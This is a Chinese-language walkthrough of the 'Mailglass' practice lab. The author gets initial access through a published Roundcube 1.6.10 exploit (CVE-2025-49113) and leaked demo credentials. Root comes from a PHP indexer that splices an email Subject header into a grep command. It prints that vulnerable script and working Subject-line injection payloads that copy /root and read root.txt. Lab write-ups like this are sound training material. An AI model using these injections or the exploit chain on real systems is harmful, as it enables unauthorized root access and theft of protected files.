靶机：Mailglass
作者：Sublarge (QQ: 1469196548)
靶机ID: 787
系统：Linux
难度：Easy

# user
先扫描一下
nmap显示只开了22、80端口，但是dirsearch直接扫描出来一个/it有重定向
直接导航到这个/it查看
```
- **2026-10-18** — Legacy webmail front-end (Roundcube 1.6.x) set read-only for all migrated staff accounts. The shared _demo_ mailbox is retained for the external audit team until 2026-12-31.
```
明显没有到12-31日
下面有邮箱清单
```
demo@mailglass.local	IT (shared)	active	Audit-retained demo mailbox. Credential resets are handled through the change workflow — see MG-1042.
```
看一下工单就获得了用户名和账号
```
username: demo@mailglass.local
password: demo12345
```

打开/CHANGELOG.md
发现服务的版本，Roundcube Webmail 1.6.10
```bash
┌──(kali㉿kali)-[~]
└─$ searchsploit roundcube
---------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                              |  Path
---------------------------------------------------------------------------- ---------------------------------
Roundcube 1.2.2 - Remote Code Execution                                     | php/webapps/40892.txt
Roundcube 1.6.10 - Remote Code Execution (RCE)                              | multiple/webapps/52324.NA
Roundcube rcfilters plugin 2.1.6 - Cross-Site Scripting                     | linux/webapps/45437.txt
Roundcube Webmail - Multiple Vulnerabilities                                | php/webapps/11036.txt
Roundcube Webmail 0.1 - 'index.php' Cross-Site Scripting                    | php/webapps/28988.txt
Roundcube Webmail 0.1 - CSS Expression Input Validation                     | php/webapps/30877.txt
Roundcube Webmail 0.2 - Cross-Site Scripting                                | php/webapps/33473.txt
Roundcube Webmail 0.2-3 Beta - Code Execution                               | php/webapps/7549.txt
Roundcube Webmail 0.2b - Remote Code Execution                              | php/webapps/7553.sh
Roundcube Webmail 0.3.1 - Cross-Site Request Forgery / SQL Injection        | php/webapps/17957.txt
Roundcube Webmail 0.8.0 - Persistent Cross-Site Scripting                   | php/webapps/20549.py
Roundcube Webmail 1.1.3 - Directory Traversal                               | php/webapps/39245.txt
Roundcube Webmail 1.2 - File Disclosure                                     | php/webapps/49510.py
Roundcube Webmail 1.6.6 - Stored Cross Site Scripting (XSS)                 | php/webapps/52173.txt
---------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Result
```
有一个1.6.10的cve，应该是cve，吧
小小用一下ai，找一下cve 2025-49113
使用仓库`https://github.com/fearsoff-org/CVE-2025-49113.git`
直接反弹shell，获得www-data权限
获取flag
```
flag{user-442f14a6c64470e8a9a04893dcd118ba}
```
# root
查看当前文件夹
```bash
Mailglass:/var/lib/mailglass/indexer$ ls -l
ls -l
total 8
drwxrwxr-x 2 root apache 4096 Dec  4 09:12 queue
-rw-r--r-- 1 root root    787 Oct 18 12:55 run.php
```
run是root权限，可以读
看一下内容
```php
<?php
// Mailglass audit indexer: refresh the free-text index for the export.
// One pass per supervisor cycle. Queued messages are dropped into ./queue
// by the webmail importer and picked up here.

$queue = '/var/lib/mailglass/indexer/queue';
$log   = '/var/lib/mailglass/logs/index.log';

foreach (glob($queue . '/*.eml') ?: [] as $file) {
    // subject line for the free-text index
    $subject = trim((string) @shell_exec('sed -n "s/^Subject: //p" ' . escapeshellarg($file)));

    // de-duplicate: skip messages whose subject already appears in the queue
    $seen = shell_exec('grep -l ' . $subject . ' ' . $queue . '/*.eml 2>/dev/null');

    file_put_contents(
        $log,
        date('c') . "\t" . basename($file) . "\t" . $subject . PHP_EOL,
        FILE_APPEND
    );
}
```

里面grep -l直接吧`$subject`拼接进命令行，而`$subject`来自.eml的Subject头
所以可以直接命令行拼接
然后再看一下这个subject来自哪里
来自.eml的Subject
而目录apache是可以写的
```bash
grep -l <我们的 Subject> /var/lib/mailglass/indexer/queue/*.eml 2>/dev/null
```
直接用这个命令就可以了
注意一定要写/etc/hostname，没有文件参数时grep读取stdin会把root卡住
```
Subject: x /etc/hostname; cp -a /root /tmp/rootdump 2>/dev/null; chmod -R 755 /tmp/rootdump 2>/dev/null; ls -la /root > /tmp/rootls 2>&1; chmod 644 /tmp/rootls; #
```
所以可以直接写进去
```bash
printf 'Subject: x /etc/hostname; cat /root/root.txt > /tmp/r.txt; chmod 644 /tmp/r.txt; #\nFrom: a@b\nTo: c@d\n\nhi\n' > queue/probe.eml
```
30秒后直接看r.txt就行了
